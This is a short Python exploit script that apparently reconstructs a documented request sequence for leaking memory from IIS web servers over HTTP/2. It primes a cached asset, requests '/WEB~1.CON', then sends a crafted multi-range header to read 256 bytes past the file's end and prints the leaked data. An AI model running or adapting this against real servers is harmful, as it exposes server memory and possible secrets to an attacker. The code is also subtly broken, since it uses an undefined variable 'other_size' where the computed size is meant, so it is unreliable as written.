#!/usr/bin/env python3
# Reconstruction of the request sequence documented at https://iis2bleed.com/.
# Not the unpublished iisbleed.py binary/source; no ViewState payload stage.
import sys
import httpx

def recover():
    origin = sys.argv[1].rstrip("/")
    vehicle = origin + "/assets/logo.png"
    client = httpx.Client(http2=True)
    client.get(vehicle)
    cached = client.get(vehicle)
    size = len(cached.content)
    client.get(origin + "/WEB~1.CON")
    client.get(origin + "/WEB~1.CON")
    # First range is unsatisfiable. The stale second slot reads 256 bytes past EOF.
    leaked = client.get(vehicle, headers={"Range": f"bytes={other_size}-,256-"})
    sys.stdout.buffer.write(leaked.content)

if __name__ == "__main__":
    recover()
